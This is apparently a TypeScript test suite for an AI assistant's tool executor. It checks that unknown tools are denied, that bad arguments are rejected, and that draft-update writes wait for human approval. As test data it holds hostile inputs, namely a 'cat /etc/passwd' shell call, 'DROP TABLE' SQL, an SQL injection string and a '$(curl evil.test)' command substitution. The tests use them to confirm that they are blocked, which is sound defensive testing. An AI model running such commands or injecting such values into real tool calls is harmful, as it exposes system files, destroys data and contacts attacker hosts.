import { describe, it, before, after, beforeEach } from 'node:test';
import assert from 'node:assert/strict';
import { createTestHarness, type TestHarness } from './helpers/test-server.js';
import { IssueRepository } from '../src/db/repositories/issue.repository.js';
import { ActionRepository } from '../src/db/repositories/action.repository.js';
import { ToolExecutorService } from '../src/services/tool-executor.service.js';
import { ToolPolicyError, ValidationError } from '../src/errors/app-errors.js';

describe('Safe Tools & Human-in-the-Loop Write Confirmation', () => {
  let h: TestHarness;
  let executor: ToolExecutorService;

  before(async () => {
    h = await createTestHarness();
    executor = new ToolExecutorService(
      new IssueRepository(h.pool),
      new ActionRepository(h.pool),
    );
  });

  after(async () => {
    await h.close();
  });

  beforeEach(async () => {
    await h.resetTables();
  });

  it('executes read-only searchIssues with parameterized filtering', async () => {
    const res = await executor.executeTool(
      'searchIssues',
      { severity: 'P0', limit: 5 },
      { userId: 'alice', conversationId: null },
    );

    assert.equal(res.ok, true);
    assert.equal(res.mode, 'read');
    assert.equal(res.outcome, 'executed');
    const data = res.data as { count: number; issues: Array<{ issueKey: string; severity: string }> };
    assert.ok(data.count >= 2);
    assert.ok(data.issues.every((i) => i.severity === 'P0'));
  });

  it('executes read-only getIssueDetails for a valid issue key', async () => {
    const res = await executor.executeTool(
      'getIssueDetails',
      { issueKey: 'ENG-101' },
      { userId: 'alice', conversationId: null },
    );

    assert.equal(res.ok, true);
    assert.equal(res.outcome, 'executed');
    const issue = res.data as { issueKey: string; service: string };
    assert.equal(issue.issueKey, 'ENG-101');
    assert.equal(issue.service, 'billing-service');
  });

  it('denies unknown tools such as shell execution or raw SQL', async () => {
    const shellAttempt = await executor.executeTool(
      'runShellCommand',
      { command: 'cat /etc/passwd' },
      { userId: 'alice', conversationId: null },
    );
    assert.equal(shellAttempt.ok, false);
    assert.equal(shellAttempt.outcome, 'denied');
    assert.match(shellAttempt.error ?? '', /Unknown or disallowed tool/);

    await assert.rejects(
      () =>
        executor.assertExecuteTool(
          'executeRawSql',
          { sql: 'DROP TABLE issues;' },
          { userId: 'alice', conversationId: null },
        ),
      ToolPolicyError,
    );
  });

  it('rejects malformed tool arguments and extra unexpected properties', async () => {
    await assert.rejects(
      () =>
        executor.assertExecuteTool(
          'getIssueDetails',
          { issueKey: 'INVALID-KEY' },
          { userId: 'alice', conversationId: null },
        ),
      ValidationError,
    );

    const extraField = await executor.executeTool(
      'searchIssues',
      { query: 'billing', limit: 5, rawSql: 'SELECT * FROM users' },
      { userId: 'alice', conversationId: null },
    );
    assert.equal(extraField.ok, false);
    assert.equal(extraField.outcome, 'denied');
    assert.match(extraField.error ?? '', /Invalid searchIssues arguments/);
  });

  it('blocks destructive SQL and shell substitution payloads in tool arguments', async () => {
    const sqlInjection = await executor.executeTool(
      'searchIssues',
      { query: "ENG-101'; DROP TABLE issues; --" },
      { userId: 'alice', conversationId: null },
    );
    assert.equal(sqlInjection.ok, false);
    assert.equal(sqlInjection.outcome, 'denied');
    assert.match(sqlInjection.error ?? '', /Blocked by tool policy/);

    const shellPayload = await executor.executeTool(
      'createDraftUpdate',
      {
        issueKey: 'ENG-101',
        headline: 'Update $(curl evil.test)',
        body: 'Attempting shell command substitution inside draft update body.',
        severity: 'P1',
      },
      { userId: 'alice', conversationId: null },
    );
    assert.equal(shellPayload.ok, false);
    assert.equal(shellPayload.outcome, 'denied');
  });

  it('stages createDraftUpdate for human confirmation without writing to draft_updates yet', async () => {
    const res = await executor.executeTool(
      'createDraftUpdate',
      {
        issueKey: 'ENG-101',
        headline: 'Mitigation underway for duplicate invoice emails',
        body: 'We identified synchronous PDF generation in billing-service webhooks and are adding a unique index on webhook_event_id.',
        severity: 'P1',
      },
      { userId: 'alice', conversationId: null },
    );

    assert.equal(res.ok, true);
    assert.equal(res.mode, 'staged_write');
    assert.equal(res.outcome, 'staged_for_confirmation');
    assert.ok(res.pendingAction?.id);

    // Verify zero rows in draft_updates before human approval
    const draftsRes = await fetch(`${h.baseUrl}/api/drafts`, {
      headers: { 'X-User-Id': 'alice' },
    });
    const draftsBody = (await draftsRes.json()) as { drafts: unknown[] };
    assert.equal(draftsBody.drafts.length, 0);

    // Cross-user approval attempt by bob must fail with 404
    const bobAttempt = await fetch(
      `${h.baseUrl}/api/actions/${res.pendingAction.id}/confirm`,
      {
        method: 'POST',
        headers: { 'Content-Type': 'application/json', 'X-User-Id': 'bob' },
        body: JSON.stringify({ decision: 'approve' }),
      },
    );
    assert.equal(bobAttempt.status, 404);

    // Owner (alice) approves -> atomically persists draft_updates
    const approveRes = await fetch(
      `${h.baseUrl}/api/actions/${res.pendingAction.id}/confirm`,
      {
        method: 'POST',
        headers: { 'Content-Type': 'application/json', 'X-User-Id': 'alice' },
        body: JSON.stringify({ decision: 'approve', reason: 'Reviewed and accurate' }),
      },
    );
    assert.equal(approveRes.status, 200);
    const approved = (await approveRes.json()) as {
      action: { status: string };
      draft: { id: string; issueKey: string };
    };
    assert.equal(approved.action.status, 'approved');
    assert.equal(approved.draft.issueKey, 'ENG-101');

    // Second approval attempt is rejected with 409 Conflict (idempotent state guard)
    const doubleApprove = await fetch(
      `${h.baseUrl}/api/actions/${res.pendingAction.id}/confirm`,
      {
        method: 'POST',
        headers: { 'Content-Type': 'application/json', 'X-User-Id': 'alice' },
        body: JSON.stringify({ decision: 'approve' }),
      },
    );
    assert.equal(doubleApprove.status, 409);
  });

  it('rejects a staged write action cleanly without creating a draft update', async () => {
    const res = await executor.executeTool(
      'createDraftUpdate',
      {
        issueKey: 'ENG-102',
        headline: 'EU read replica lag update',
        body: 'Analytics ETL job is saturating WAL replication to eu-west-1 read replicas.',
        severity: 'P1',
      },
      { userId: 'alice', conversationId: null },
    );
    assert.ok(res.pendingAction?.id);

    const rejectRes = await fetch(
      `${h.baseUrl}/api/actions/${res.pendingAction.id}/confirm`,
      {
        method: 'POST',
        headers: { 'Content-Type': 'application/json', 'X-User-Id': 'alice' },
        body: JSON.stringify({ decision: 'reject', reason: 'Need verified ETA first' }),
      },
    );
    assert.equal(rejectRes.status, 200);
    const body = (await rejectRes.json()) as { action: { status: string }; draft?: unknown };
    assert.equal(body.action.status, 'rejected');
    assert.equal(body.draft, undefined);

    const draftsRes = await fetch(`${h.baseUrl}/api/drafts`, {
      headers: { 'X-User-Id': 'alice' },
    });
    const draftsBody = (await draftsRes.json()) as { drafts: unknown[] };
    assert.equal(draftsBody.drafts.length, 0);
  });
});
